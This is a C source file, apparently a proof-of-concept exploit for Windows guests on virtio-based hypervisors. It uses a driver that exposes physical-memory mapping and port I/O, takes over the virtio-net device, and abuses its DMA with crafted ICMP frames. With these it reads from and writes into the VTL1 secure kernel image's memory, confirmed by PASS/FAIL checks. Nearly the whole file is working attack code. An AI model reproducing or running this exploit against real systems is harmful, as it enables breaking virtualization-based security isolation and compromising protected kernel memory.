#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>
#include <initguid.h>
#include <setupapi.h>
#include <devguid.h>
#include <cfgmgr32.h>
#include <iphlpapi.h>
#include <stdio.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <wchar.h>
#include <setjmp.h>

#define IOCTL_MAP_PHYS    0x222030UL
#define IOCTL_UNMAP_PHYS  0x222034UL
#define IOCTL_IN_BYTE     0x222018UL
#define IOCTL_IN_WORD     0x22201CUL
#define IOCTL_IN_DWORD    0x222020UL
#define IOCTL_OUT_BYTE    0x222024UL
#define IOCTL_OUT_WORD    0x222028UL
#define IOCTL_OUT_DWORD   0x22202CUL

#define BUF_TX       0x000
#define BUF_PAYLOAD  0x200
#define BUF_RX       0x400

typedef struct _MAP_REQ { ULONG BusNumber; ULONG Reserved; ULONGLONG PhysicalAddress; ULONG Size; ULONG Reserved2; } MAP_REQ;
typedef struct _UNMAP_REQ { PVOID BaseAddress; ULONG Reserved; } UNMAP_REQ;
typedef struct _PORT_REQ { ULONG BusNumber; ULONG PortAddress; ULONG Value; } PORT_REQ;
typedef struct { uint64_t addr; uint32_t len; uint16_t flags; uint16_t next; } VQ_DESC;
typedef struct { volatile uint16_t flags; volatile uint16_t idx; volatile uint16_t ring[256]; } VQ_AVAIL;
typedef struct { uint32_t id; uint32_t len; } VQ_USED_ELEM;
typedef struct { volatile uint16_t flags; volatile uint16_t idx; volatile VQ_USED_ELEM ring[256]; } VQ_USED;

static jmp_buf g_jmp; static volatile LONG g_guard=0;
static LONG CALLBACK VH(PEXCEPTION_POINTERS e){(void)e; if(g_guard){g_guard=0;longjmp(g_jmp,1);} return EXCEPTION_CONTINUE_SEARCH;}
static BOOL safe_read8(const volatile unsigned char *a, unsigned char o[8]){ if(setjmp(g_jmp)==0){g_guard=1;for(int i=0;i<8;i++)o[i]=a[i];g_guard=0;return TRUE;} return FALSE; }

static HANDLE g_h = INVALID_HANDLE_VALUE;
static PVOID map_phys(ULONGLONG pa, ULONG size){ MAP_REQ r; memset(&r,0,sizeof(r)); r.BusNumber=0xFFFFFFFF; r.PhysicalAddress=pa; r.Size=size; DWORD b=0; if(!DeviceIoControl(g_h,IOCTL_MAP_PHYS,&r,sizeof(r),&r,sizeof(r),&b,NULL)) return NULL; return (PVOID)((ULONG_PTR)r.Reserved<<32|r.BusNumber); }
static void unmap_phys(PVOID base){ UNMAP_REQ r; memset(&r,0,sizeof(r)); r.BaseAddress=base; DWORD b=0; DeviceIoControl(g_h,IOCTL_UNMAP_PHYS,&r,sizeof(r),&r,sizeof(r),&b,NULL); }

static BOOL in_b(ULONG p, UCHAR *v){ PORT_REQ r={0xFFFFFFFF,p,0}; DWORD b=0; BOOL ok=DeviceIoControl(g_h,IOCTL_IN_BYTE,&r,sizeof(r),&r,sizeof(r),&b,NULL); *v=(UCHAR)r.BusNumber; return ok; }
static BOOL in_w(ULONG p, USHORT *v){ PORT_REQ r={0xFFFFFFFF,p,0}; DWORD b=0; BOOL ok=DeviceIoControl(g_h,IOCTL_IN_WORD,&r,sizeof(r),&r,sizeof(r),&b,NULL); *v=(USHORT)r.BusNumber; return ok; }
static BOOL in_d(ULONG p, ULONG *v){ PORT_REQ r={0xFFFFFFFF,p,0}; DWORD b=0; BOOL ok=DeviceIoControl(g_h,IOCTL_IN_DWORD,&r,sizeof(r),&r,sizeof(r),&b,NULL); *v=r.BusNumber; return ok; }
static BOOL out_b(ULONG p, UCHAR v){ PORT_REQ r={0xFFFFFFFF,p,v}; DWORD b=0; return DeviceIoControl(g_h,IOCTL_OUT_BYTE,&r,sizeof(r),&r,sizeof(r),&b,NULL); }
static BOOL out_w(ULONG p, USHORT v){ PORT_REQ r={0xFFFFFFFF,p,v}; DWORD b=0; return DeviceIoControl(g_h,IOCTL_OUT_WORD,&r,sizeof(r),&r,sizeof(r),&b,NULL); }
static BOOL out_d(ULONG p, ULONG v){ PORT_REQ r={0xFFFFFFFF,p,v}; DWORD b=0; return DeviceIoControl(g_h,IOCTL_OUT_DWORD,&r,sizeof(r),&r,sizeof(r),&b,NULL); }
static ULONG pci_read32(int bus,int dev,int fn,ULONG off){ ULONG a=0x80000000u|((ULONG)bus<<16)|((ULONG)dev<<11)|((ULONG)fn<<8)|(off&0xFC); out_d(0xCF8,a); ULONG v=0; in_d(0xCFC,&v); return v; }
static void pci_write32(int bus,int dev,int fn,ULONG off,ULONG val){ ULONG a=0x80000000u|((ULONG)bus<<16)|((ULONG)dev<<11)|((ULONG)fn<<8)|(off&0xFC); out_d(0xCF8,a); out_d(0xCFC,val); }

static BOOL setVirtioNetEnabled(BOOL enable){
    HDEVINFO set=SetupDiGetClassDevsW(&GUID_DEVCLASS_NET,NULL,NULL,DIGCF_PRESENT);
    if(set==INVALID_HANDLE_VALUE) return FALSE;
    SP_DEVINFO_DATA did; memset(&did,0,sizeof(did)); did.cbSize=sizeof(did);
    BOOL done=FALSE;
    for(DWORD i=0; SetupDiEnumDeviceInfo(set,i,&did); i++){
        wchar_t id[512]; DWORD req=0;
        if(!SetupDiGetDeviceInstanceIdW(set,&did,id,512,&req)) continue;
        if(!wcsstr(id,L"VEN_1AF4&DEV_1000")) continue;
        SP_PROPCHANGE_PARAMS p; memset(&p,0,sizeof(p));
        p.ClassInstallHeader.cbSize=sizeof(SP_CLASSINSTALL_HEADER);
        p.ClassInstallHeader.InstallFunction=DIF_PROPERTYCHANGE;
        p.StateChange=enable?DICS_ENABLE:DICS_DISABLE;
        p.Scope=DICS_FLAG_GLOBAL; p.HwProfile=0;
        if(SetupDiSetClassInstallParamsW(set,&did,&p.ClassInstallHeader,sizeof(p)))
            done=SetupDiCallClassInstaller(DIF_PROPERTYCHANGE,set,&did)!=0;
        if(done) break;
    }
    SetupDiDestroyDeviceInfoList(set);
    return done;
}

static const unsigned char MAGIC[8] = {0x44,0x44,0x43,0x56,0x4E,0x45,0x54,0x21}; // "DDCVNET!"
typedef struct { uint64_t pa; SIZE_T idx; } PAGE_ENTRY;
static unsigned char *g_buf; static SIZE_T g_npages; static PAGE_ENTRY *g_pages; static int g_nfound;
static unsigned char *g_rxq_va[3], *g_txq_va[3]; static uint64_t g_rxq_pa[3], g_txq_pa[3];
static unsigned char *g_bufpage_va; static uint64_t g_bufpage_pa;

static int cmp_page(const void *a, const void *b){
    const PAGE_ENTRY *pa=(const PAGE_ENTRY*)a, *pb=(const PAGE_ENTRY*)b;
    if(pa->pa<pb->pa) return -1; if(pa->pa>pb->pa) return 1; return 0;
}

static BOOL find_low_pages(SIZE_T npages){
    g_pages=(PAGE_ENTRY*)malloc(npages*sizeof(PAGE_ENTRY));
    if(!g_pages) return FALSE;
    g_nfound=0;
    ULONGLONG chunk=16ULL*1024*1024;
    for(ULONGLONG pa=0x100000ULL; pa<0x80000000ULL; pa+=chunk){
        ULONG sz=(ULONG)((0x80000000ULL-pa<chunk)?(0x80000000ULL-pa):chunk);
        PVOID base=map_phys(pa,sz); if(!base) continue;
        unsigned char *p=(unsigned char*)base;
        for(ULONG off=0; off<sz; off+=0x1000){
            unsigned char hdr[8]; if(!safe_read8(p+off,hdr)) continue;
            if(memcmp(hdr,MAGIC,8)==0){
                ULONGLONG idx=0; memcpy(&idx,p+off+8,8);
                if(idx<npages && g_nfound<(int)npages){ g_pages[g_nfound].pa=pa+off; g_pages[g_nfound].idx=(SIZE_T)idx; g_nfound++; }
            }
        }
        unmap_phys(base);
    }
    qsort(g_pages,g_nfound,sizeof(PAGE_ENTRY),cmp_page);
    printf("[*] found %d of %zu allocated pages in low RAM\n",g_nfound,npages);
    return g_nfound>0;
}

static BOOL choose_queue_pages(SIZE_T npages){
    (void)npages;
    int rx_i=-1, tx_i=-1;
    for(int i=0;i+2<g_nfound;i++){
        if(g_pages[i+1].pa==g_pages[i].pa+0x1000 && g_pages[i+2].pa==g_pages[i].pa+0x2000){ rx_i=i; break; }
    }
    if(rx_i<0) return FALSE;
    for(int i=rx_i+3;i+2<g_nfound;i++){
        if(g_pages[i+1].pa==g_pages[i].pa+0x1000 && g_pages[i+2].pa==g_pages[i].pa+0x2000){ tx_i=i; break; }
    }
    if(tx_i<0) return FALSE;
    for(int k=0;k<3;k++){
        g_rxq_va[k]=g_buf+g_pages[rx_i+k].idx*0x1000; g_rxq_pa[k]=g_pages[rx_i+k].pa;
        g_txq_va[k]=g_buf+g_pages[tx_i+k].idx*0x1000; g_txq_pa[k]=g_pages[tx_i+k].pa;
    }
    for(int i=0;i<g_nfound;i++){
        BOOL used=FALSE;
        for(int k=0;k<3;k++) if(g_pages[i].pa==g_rxq_pa[k] || g_pages[i].pa==g_txq_pa[k]) used=TRUE;
        if(!used){ g_bufpage_va=g_buf+g_pages[i].idx*0x1000; g_bufpage_pa=g_pages[i].pa; return TRUE; }
    }
    return FALSE;
}

static ULONG g_base;
static VQ_DESC *rx_desc, *tx_desc; static VQ_AVAIL *rx_avail, *tx_avail; static VQ_USED *rx_used, *tx_used;
static int QSIZE=256;
static uint16_t rx_avail_idx=0, rx_used_idx=0, tx_avail_idx=0, tx_used_idx=0;
static int rx_desc_next=0, tx_desc_next=0;
static UCHAR g_guest_mac[6], g_host_mac[6];
static UCHAR g_guest_ip[4]={172,30,0,2};
static UCHAR g_host_ip[4]={172,30,0,1};
static uint16_t g_ip_id=0x1234;
static uint16_t g_icmp_id=0x4242, g_icmp_seq=1;

static BOOL vq_init(ULONG base){
    g_base=base;
    out_b(base+0x12,0); Sleep(50);
    UCHAR st=0; in_b(base+0x12,&st); printf("[*] after reset status=0x%02x\n",st);
    ULONG hf=0; in_d(base+0x00,&hf); printf("[*] host features=0x%08lx\n",hf);
    out_d(base+0x04,0);
    out_b(base+0x12,0x0b);
    in_b(base+0x12,&st); printf("[*] status after features=0x%02x\n",st);
    out_w(base+0x0e,0); USHORT q0=0; in_w(base+0x0c,&q0);
    out_w(base+0x0e,1); USHORT q1=0; in_w(base+0x0c,&q1);
    printf("[*] queue sizes: rx=%u tx=%u\n",q0,q1);
    QSIZE=q0; if(q1<QSIZE) QSIZE=q1; if(QSIZE>256) QSIZE=256;
    size_t used_off=(16*QSIZE + 4 + 2*QSIZE + 0xFFF) & ~0xFFFULL;
    printf("[*] using queue size %d, used_off=0x%zx\n",QSIZE,used_off);
    if(QSIZE!=256){ printf("[-] unexpected queue size %d (need 256)\n",QSIZE); return FALSE; }
    rx_desc=(VQ_DESC*)g_rxq_va[0]; rx_avail=(VQ_AVAIL*)g_rxq_va[1]; rx_used=(VQ_USED*)g_rxq_va[2];
    tx_desc=(VQ_DESC*)g_txq_va[0]; tx_avail=(VQ_AVAIL*)g_txq_va[1]; tx_used=(VQ_USED*)g_txq_va[2];
    for(int k=0;k<3;k++){ memset(g_rxq_va[k],0,0x1000); memset(g_txq_va[k],0,0x1000); }
    memset(g_bufpage_va,0,0x1000);
    out_w(base+0x0e,0); out_d(base+0x08,(ULONG)(g_rxq_pa[0]>>12));
    out_w(base+0x0e,1); out_d(base+0x08,(ULONG)(g_txq_pa[0]>>12));
    out_b(base+0x12,0x0f);
    in_b(base+0x12,&st); printf("[*] final status=0x%02x\n",st);
    rx_avail_idx=rx_used_idx=tx_avail_idx=tx_used_idx=0; rx_desc_next=tx_desc_next=0;
    return TRUE;
}

static int rx_arm(uint64_t pa, uint32_t len){
    int idx=rx_desc_next++;
    rx_desc[idx].addr=pa; rx_desc[idx].len=len; rx_desc[idx].flags=2; rx_desc[idx].next=0;
    uint16_t a=rx_avail->idx;
    rx_avail->ring[a % QSIZE]=(uint16_t)idx;
    MemoryBarrier(); rx_avail->idx=a+1; MemoryBarrier();
    out_w(g_base+0x10,0);
    return idx;
}
static BOOL rx_wait(int timeout_ms, uint32_t *out_len){
    for(int i=0;i<timeout_ms;i++){
        MemoryBarrier();
        if(rx_used->idx != rx_used_idx){
            uint16_t u=rx_used_idx % QSIZE;
            *out_len=rx_used->ring[u].len;
            rx_used_idx++;
            return TRUE;
        }
        Sleep(1);
    }
    return FALSE;
}
static BOOL tx_send(uint64_t hdr_pa, uint32_t hdr_len, uint64_t pay_pa, uint32_t pay_len){
    int idx=tx_desc_next;
    if(pay_len){
        tx_desc[idx].addr=hdr_pa; tx_desc[idx].len=hdr_len; tx_desc[idx].flags=1; tx_desc[idx].next=(uint16_t)(idx+1);
        tx_desc[idx+1].addr=pay_pa; tx_desc[idx+1].len=pay_len; tx_desc[idx+1].flags=0; tx_desc[idx+1].next=0;
        tx_desc_next+=2;
    } else {
        tx_desc[idx].addr=hdr_pa; tx_desc[idx].len=hdr_len; tx_desc[idx].flags=0; tx_desc[idx].next=0;
        tx_desc_next+=1;
    }
    uint16_t a=tx_avail->idx;
    tx_avail->ring[a % QSIZE]=(uint16_t)idx;
    MemoryBarrier(); tx_avail->idx=a+1; MemoryBarrier();
    out_w(g_base+0x10,1);
    for(int i=0;i<2000;i++){
        MemoryBarrier();
        if(tx_used->idx != tx_used_idx){ tx_used_idx++; return TRUE; }
        Sleep(1);
    }
    return FALSE;
}

static void get_mac(UCHAR mac[6]){
    for(int i=0;i<6;i++) in_b(g_base+0x14+i,&mac[i]);
    printf("[*] guest MAC %02x:%02x:%02x:%02x:%02x:%02x\n",mac[0],mac[1],mac[2],mac[3],mac[4],mac[5]);
}

static BOOL parse_ipv4(const char *s, UCHAR out[4]){
    unsigned a=0,b=0,c=0,d=0;
    if(sscanf(s,"%u.%u.%u.%u",&a,&b,&c,&d)!=4) return FALSE;
    if(a>255||b>255||c>255||d>255) return FALSE;
    out[0]=(UCHAR)a; out[1]=(UCHAR)b; out[2]=(UCHAR)c; out[3]=(UCHAR)d;
    return TRUE;
}

static BOOL get_network_config(UCHAR guest_ip[4], UCHAR host_ip[4], UCHAR guest_mac[6]){
    ULONG size=0;
    ULONG flags=GAA_FLAG_INCLUDE_GATEWAYS;
    DWORD rc=GetAdaptersAddresses(AF_INET,flags,NULL,NULL,&size);
    if(rc!=ERROR_BUFFER_OVERFLOW){ printf("[-] GetAdaptersAddresses size query failed: %lu\n",(unsigned long)rc); return FALSE; }
    PIP_ADAPTER_ADDRESSES addrs=(PIP_ADAPTER_ADDRESSES)malloc(size);
    if(!addrs) return FALSE;
    rc=GetAdaptersAddresses(AF_INET,flags,NULL,addrs,&size);
    if(rc!=NO_ERROR){ printf("[-] GetAdaptersAddresses failed: %lu\n",(unsigned long)rc); free(addrs); return FALSE; }
    BOOL found=FALSE;
    for(int pass=0; pass<2 && !found; pass++){
        for(PIP_ADAPTER_ADDRESSES a=addrs; a; a=a->Next){
            if(a->IfType!=6 && a->IfType!=71) continue;
            BOOL is_virtio = (a->Description && wcsstr(a->Description,L"VirtIO")) ||
                             (a->FriendlyName && wcsstr(a->FriendlyName,L"VirtIO"));
            if(pass==0 && !is_virtio) continue;
            PIP_ADAPTER_UNICAST_ADDRESS ua=a->FirstUnicastAddress;
            while(ua && ua->Address.lpSockaddr && ua->Address.lpSockaddr->sa_family!=AF_INET) ua=ua->Next;
            if(!ua) continue;
            PIP_ADAPTER_GATEWAY_ADDRESS ga=a->FirstGatewayAddress;
            while(ga && ga->Address.lpSockaddr && ga->Address.lpSockaddr->sa_family!=AF_INET) ga=ga->Next;
            if(!ga) continue;
            struct sockaddr_in *sin=(struct sockaddr_in*)ua->Address.lpSockaddr;
            struct sockaddr_in *gin=(struct sockaddr_in*)ga->Address.lpSockaddr;
            memcpy(guest_ip,&sin->sin_addr,4);
            memcpy(host_ip,&gin->sin_addr,4);
            if(a->PhysicalAddressLength==6) memcpy(guest_mac,a->PhysicalAddress,6);
            printf("[*] auto-detected adapter ifIndex=%lu: guest IP %u.%u.%u.%u, gateway %u.%u.%u.%u\n",
                (unsigned long)a->IfIndex,guest_ip[0],guest_ip[1],guest_ip[2],guest_ip[3],host_ip[0],host_ip[1],host_ip[2],host_ip[3]);
            if(a->PhysicalAddressLength==6) printf("[*] adapter MAC %02x:%02x:%02x:%02x:%02x:%02x\n",guest_mac[0],guest_mac[1],guest_mac[2],guest_mac[3],guest_mac[4],guest_mac[5]);
            found=TRUE; break;
        }
    }
    free(addrs);
    return found;
}

static uint16_t ip_checksum(const uint8_t *p, int len){
    uint32_t sum=0;
    for(int i=0;i<len;i+=2){ uint16_t w=((uint16_t)p[i]<<8)|(i+1<len?p[i+1]:0); sum+=w; }
    while(sum>>16) sum=(sum&0xffff)+(sum>>16);
    return (uint16_t)~sum;
}

static BOOL arp_resolve(void){
    unsigned char *hdr=g_bufpage_va+BUF_TX;
    unsigned char *p=hdr+10;
    memset(p,0xFF,6); p+=6; memcpy(p,g_guest_mac,6); p+=6; p[0]=0x08; p[1]=0x06; p+=2;
    p[0]=0x00; p[1]=0x01; p[2]=0x08; p[3]=0x00; p[4]=6; p[5]=4; p[6]=0x00; p[7]=0x01; p+=8;
    memcpy(p,g_guest_mac,6); p+=6; memcpy(p,g_guest_ip,4); p+=4; memset(p,0,6); p+=6; memcpy(p,g_host_ip,4); p+=4;
    uint32_t rlen=0;
    rx_arm(g_bufpage_pa+BUF_RX,2048);
    if(!tx_send(g_bufpage_pa+BUF_TX,52,0,0)){ printf("[-] ARP TX failed\n"); return FALSE; }
    unsigned char *rb=g_bufpage_va+BUF_RX;
    for(int tries=0;tries<10;tries++){
        if(!rx_wait(2000,&rlen)){ printf("[-] ARP RX timeout\n"); return FALSE; }
        if(rb[22]==0x08 && rb[23]==0x06 && rb[30]==0x00 && rb[31]==0x02){
            memcpy(g_host_mac,rb+32,6);
            printf("[+] ARP reply: host MAC %02x:%02x:%02x:%02x:%02x:%02x\n",g_host_mac[0],g_host_mac[1],g_host_mac[2],g_host_mac[3],g_host_mac[4],g_host_mac[5]);
            return TRUE;
        }
        printf("[*] ignoring non-ARP frame len=%u ethertype=%02x%02x\n",rlen,rb[22],rb[23]);
        rx_arm(g_bufpage_pa+BUF_RX,2048);
    }
    printf("[-] no ARP reply after 10 frames\n");
    return FALSE;
}

static void build_icmp_echo_frame(unsigned char *f, const unsigned char *payload, uint32_t payload_len){
    memset(f,0,52+payload_len);
    unsigned char *eth=f+10;
    memcpy(eth,g_host_mac,6); memcpy(eth+6,g_guest_mac,6); eth[12]=0x08; eth[13]=0x00;
    unsigned char *ip=eth+14;
    uint16_t tot=(uint16_t)(20+8+payload_len);
    ip[0]=0x45; ip[1]=0; ip[2]=(tot>>8)&0xff; ip[3]=tot&0xff;
    ip[4]=(g_ip_id>>8)&0xff; ip[5]=g_ip_id&0xff; g_ip_id++;
    ip[6]=0; ip[7]=0; ip[8]=64; ip[9]=1; ip[10]=0; ip[11]=0;
    memcpy(ip+12,g_guest_ip,4); memcpy(ip+16,g_host_ip,4);
    uint16_t csum=ip_checksum(ip,20);
    ip[10]=(csum>>8)&0xff; ip[11]=csum&0xff;
    unsigned char *icmp=ip+20;
    icmp[0]=8; icmp[1]=0; icmp[2]=0; icmp[3]=0;
    icmp[4]=(g_icmp_id>>8)&0xff; icmp[5]=g_icmp_id&0xff;
    icmp[6]=0; icmp[7]=g_icmp_seq&0xff; g_icmp_seq++;
    memcpy(icmp+8,payload,payload_len);
    uint16_t ics=ip_checksum(icmp,8+payload_len);
    icmp[2]=(ics>>8)&0xff; icmp[3]=ics&0xff;
}

static void build_proto_header(unsigned char *h){
    memset(h,0,44);
    unsigned char *eth=h+10;
    memcpy(eth,g_host_mac,6); memcpy(eth+6,g_guest_mac,6); eth[12]=0x08; eth[13]=0x00;
    unsigned char *ip=eth+14;
    uint16_t tot=20+8;
    ip[0]=0x45; ip[1]=0; ip[2]=(tot>>8)&0xff; ip[3]=tot&0xff;
    ip[4]=(g_ip_id>>8)&0xff; ip[5]=g_ip_id&0xff; g_ip_id++;
    ip[6]=0; ip[7]=0; ip[8]=64; ip[9]=253; ip[10]=0; ip[11]=0;
    memcpy(ip+12,g_guest_ip,4); memcpy(ip+16,g_host_ip,4);
    uint16_t csum=ip_checksum(ip,20);
    ip[10]=(csum>>8)&0xff; ip[11]=csum&0xff;
}

static BOOL parse_proto_unreachable(const unsigned char *rb, uint32_t flen, unsigned char out[8]){
    if(flen<24) return FALSE;
    if(rb[22]!=0x08 || rb[23]!=0x00) return FALSE;
    int ihl=(rb[24]&0x0f)*4; if(ihl<20) return FALSE;
    if((uint32_t)(24+ihl+8)>flen) return FALSE;
    if(rb[24+9]!=1) return FALSE;
    int icmp_off=24+ihl;
    if(rb[icmp_off]!=3) return FALSE;
    if(rb[icmp_off+1]!=2) return FALSE;
    int orig_ip_off=icmp_off+8;
    if((uint32_t)(orig_ip_off+20)>flen) return FALSE;
    int orig_ihl=(rb[orig_ip_off]&0x0f)*4; if(orig_ihl<20) return FALSE;
    if(rb[orig_ip_off+9]!=253) return FALSE;
    int payload_off=orig_ip_off+orig_ihl;
    if((uint32_t)(payload_off+8)>flen) return FALSE;
    memcpy(out,rb+payload_off,8);
    return TRUE;
}

static BOOL vtl1_read8(uint64_t pa, unsigned char out[8]){
    unsigned char *hdr=g_bufpage_va+BUF_TX;
    build_proto_header(hdr);
    rx_arm(g_bufpage_pa+BUF_RX,2048);
    if(!tx_send(g_bufpage_pa+BUF_TX,44,pa,8)) return FALSE;
    unsigned char *rb=g_bufpage_va+BUF_RX;
    for(int tries=0;tries<4;tries++){
        uint32_t flen=0;
        if(!rx_wait(1500,&flen)) return FALSE;
        if(parse_proto_unreachable(rb,flen,out)) return TRUE;
        printf("[*] vtl1_read8: ignoring frame len=%u (expected ICMP protocol-unreachable)\n",flen);
        rx_arm(g_bufpage_pa+BUF_RX,2048);
    }
    return FALSE;
}

static BOOL vtl1_read(uint64_t pa, uint32_t len, unsigned char *out){
    uint32_t off=0;
    while(off<len){
        unsigned char chunk[8];
        BOOL ok=FALSE;
        for(int attempt=0; attempt<3 && !ok; attempt++){
            if(attempt>0) Sleep(1200);
            ok=vtl1_read8(pa+off,chunk);
        }
        if(!ok){ printf("[-] VTL1 read failed at offset %u\n",off); return FALSE; }
        uint32_t n=(len-off<8)?(len-off):8;
        memcpy(out+off,chunk,n);
        off+=n;
        if(off<len) Sleep(1100);
    }
    return TRUE;
}

static BOOL vtl1_write_icmp(uint64_t target_pa, const unsigned char *payload, uint32_t len){
    unsigned char *frame=g_bufpage_va+BUF_TX;
    build_icmp_echo_frame(frame,payload,len);
    rx_arm(target_pa,2048);
    if(!tx_send(g_bufpage_pa+BUF_TX,52+len,0,0)){ printf("[-] ICMP echo TX failed\n"); return FALSE; }
    uint32_t flen=0;
    if(!rx_wait(3000,&flen)){ printf("[-] ICMP echo RX timeout\n"); return FALSE; }
    printf("[+] ICMP echo reply DMA-written to VTL1 target (frame len=%u)\n",flen);
    return TRUE;
}

static void hexdump(const unsigned char *p, size_t n){
    for(size_t i=0;i<n;i++){ if((i%16)==0) printf("    %04zx: ",i); printf("%02x ",p[i]); if((i%16)==15) printf("\n"); }
    if(n%16) printf("\n");
}

int main(int argc, char **argv){
    AddVectoredExceptionHandler(1,VH);
    if(argc<2){ printf("usage: %s <securekernel_image_pa> [cave_rva] [guest_ip] [gateway_ip]\n",argv[0]); return 2; }
    uint64_t image_pa=_strtoui64(argv[1],NULL,0);
    uint64_t cave_rva=argc>2?_strtoui64(argv[2],NULL,0):0xf0260ULL;
    uint64_t cave_pa=image_pa+cave_rva;
    const char *marker="VTL1-WRITE-OK!";
    size_t marker_len=strlen(marker);
    printf("[*] image_pa=0x%llx cave_rva=0x%llx cave_pa=0x%llx marker='%s'\n",(unsigned long long)image_pa,(unsigned long long)cave_rva,(unsigned long long)cave_pa,marker);

    g_h=CreateFileA("\\\\.\\DDCHELPER",GENERIC_READ|GENERIC_WRITE,0,NULL,OPEN_EXISTING,0,NULL);
    if(g_h==INVALID_HANDLE_VALUE){ printf("[-] open \\\\.\\DDCHELPER failed %lu\n",GetLastError()); return 1; }

    printf("[*] allocating 512MB and scanning low RAM...\n");
    SIZE_T mb=512; g_npages=mb*256; SIZE_T alloc_size=g_npages*0x1000;
    g_buf=(unsigned char*)VirtualAlloc(NULL,alloc_size,MEM_COMMIT|MEM_RESERVE,PAGE_READWRITE);
    if(!g_buf){ printf("[-] VirtualAlloc failed %lu\n",GetLastError()); return 1; }
    for(SIZE_T i=0;i<g_npages;i++){ memcpy(g_buf+i*0x1000,MAGIC,8); memcpy(g_buf+i*0x1000+8,&i,sizeof(i)); g_buf[i*0x1000+16]=0x5A; }
    if(!find_low_pages(g_npages)){ printf("[-] no low pages found\n"); return 1; }
    if(!choose_queue_pages(g_npages)){
        printf("[-] could not find two 3-page runs + buffer page in low RAM\n"); return 1;
    }
    printf("[+] RX queue pages: PA 0x%llx/0x%llx/0x%llx VA %p/%p/%p\n",(unsigned long long)g_rxq_pa[0],(unsigned long long)g_rxq_pa[1],(unsigned long long)g_rxq_pa[2],g_rxq_va[0],g_rxq_va[1],g_rxq_va[2]);
    printf("[+] TX queue pages: PA 0x%llx/0x%llx/0x%llx VA %p/%p/%p\n",(unsigned long long)g_txq_pa[0],(unsigned long long)g_txq_pa[1],(unsigned long long)g_txq_pa[2],g_txq_va[0],g_txq_va[1],g_txq_va[2]);
    printf("[+] buffer page: PA 0x%llx VA %p\n",(unsigned long long)g_bufpage_pa,g_bufpage_va);

    int bus=-1,dev=-1;
    for(int b=0;b<2 && bus<0;b++) for(int d=0;d<32;d++){ ULONG id=pci_read32(b,d,0,0); if(id==0x10001AF4u){bus=b;dev=d;break;} }
    if(bus<0){ printf("[-] virtio-net not found\n"); return 1; }
    ULONG bar0=pci_read32(bus,dev,0,0x10); ULONG base=bar0&~3u;
    printf("[*] virtio-net %02x:%02x.0 BAR0=%08lx base=%08lx\n",bus,dev,bar0,base);

    // Discover the already-assigned guest IP and default gateway before disabling the NIC driver.
    UCHAR detected_mac[6]; memset(detected_mac,0,sizeof(detected_mac));
    if(get_network_config(g_guest_ip,g_host_ip,detected_mac)){
        memcpy(g_guest_mac,detected_mac,6);
    } else {
        printf("[!] could not auto-detect guest/gateway IP; falling back to defaults %u.%u.%u.%u / %u.%u.%u.%u\n",
            g_guest_ip[0],g_guest_ip[1],g_guest_ip[2],g_guest_ip[3],g_host_ip[0],g_host_ip[1],g_host_ip[2],g_host_ip[3]);
    }
    if(argc>3){
        if(parse_ipv4(argv[3],g_guest_ip)) printf("[*] guest IP override: %u.%u.%u.%u\n",g_guest_ip[0],g_guest_ip[1],g_guest_ip[2],g_guest_ip[3]);
        else printf("[!] invalid guest_ip argument '%s'; keeping %u.%u.%u.%u\n",argv[3],g_guest_ip[0],g_guest_ip[1],g_guest_ip[2],g_guest_ip[3]);
    }
    if(argc>4){
        if(parse_ipv4(argv[4],g_host_ip)) printf("[*] gateway IP override: %u.%u.%u.%u\n",g_host_ip[0],g_host_ip[1],g_host_ip[2],g_host_ip[3]);
        else printf("[!] invalid gateway_ip argument '%s'; keeping %u.%u.%u.%u\n",argv[4],g_host_ip[0],g_host_ip[1],g_host_ip[2],g_host_ip[3]);
    }
    BOOL ok=FALSE;
    int pass_read=0,pass_write=0;

    printf("[*] disabling virtio-net driver...\n");
    setVirtioNetEnabled(FALSE); Sleep(300);
    ULONG cmd=pci_read32(bus,dev,0,0x04);
    pci_write32(bus,dev,0,0x04,(cmd&0xFFFF0000u)|((cmd&0xFFFF)|0x7));
    ULONG cap=pci_read32(bus,dev,0,0x34)&0xFC;
    for(int g=0;g<32 && cap && cap<0x100;g++){
        ULONG hdr=pci_read32(bus,dev,0,cap);
        if((hdr&0xFF)==0x01){ ULONG pm=pci_read32(bus,dev,0,cap+4); pci_write32(bus,dev,0,cap+4,pm&~3u); }
        if((hdr&0xFF)==0x11){ pci_write32(bus,dev,0,cap,hdr&~0x80000000u); }
        cap=(hdr>>8)&0xFC;
    }
    Sleep(50);
    if(!vq_init(base)){ printf("[-] vq_init failed\n"); goto cleanup; }
    get_mac(g_guest_mac);

    if(!arp_resolve()) goto cleanup;

    // --- VTL1 READ test ---
    unsigned char buf[256];
    memset(buf,0,sizeof(buf));
    if(vtl1_read(image_pa,16,buf)){
        printf("[+] VTL1 read image_pa 16 bytes:\n"); hexdump(buf,16);
        if(buf[0]=='M'&&buf[1]=='Z'){ printf("[+] VTL1 READ PASS (MZ header)\n"); pass_read=1; }
        else printf("[-] VTL1 READ FAIL (no MZ)\n");
    } else printf("[-] VTL1 read image_pa failed\n");

    memset(buf,0,sizeof(buf));
    if(vtl1_read(cave_pa,16,buf)){
        printf("[+] VTL1 read cave_pa 16 bytes:\n"); hexdump(buf,16);
        BOOL allcc=TRUE; for(int i=0;i<16;i++) if(buf[i]!=0xCC) allcc=FALSE;
        printf("[*] cave before write is %s\n", allcc?"all 0xCC":"not all 0xCC");
    } else printf("[-] VTL1 read cave_pa failed\n");

    // --- VTL1 WRITE test (ICMP echo reply DMA) ---
    printf("[*] arming RX at VTL1 cave PA 0x%llx and sending ICMP echo request...\n",(unsigned long long)cave_pa);
    if(vtl1_write_icmp(cave_pa,(const unsigned char*)marker,(uint32_t)marker_len)){
        unsigned char rb[128]; memset(rb,0,sizeof(rb));
        if(vtl1_read(cave_pa+52,marker_len,rb)){
            printf("[+] VTL1 readback at cave+52 (%zu bytes):\n",marker_len); hexdump(rb,marker_len);
            if(memcmp(rb,marker,marker_len)==0){ printf("[+] VTL1 WRITE PASS (payload landed at cave+52)\n"); pass_write=1; }
            else printf("[-] VTL1 WRITE FAIL (readback mismatch)\n");
        } else printf("[-] VTL1 readback after write failed\n");
    } else printf("[-] ICMP echo write failed\n");

    ok=(pass_read&&pass_write);
    printf("[*] RESULT: VTL1 read=%s write=%s\n",pass_read?"PASS":"FAIL",pass_write?"PASS":"FAIL");

cleanup:
    out_b(base+0x12,0);
    printf("[*] re-enabling virtio-net driver...\n");
    setVirtioNetEnabled(TRUE);
    CloseHandle(g_h);
    return ok?0:1;
}
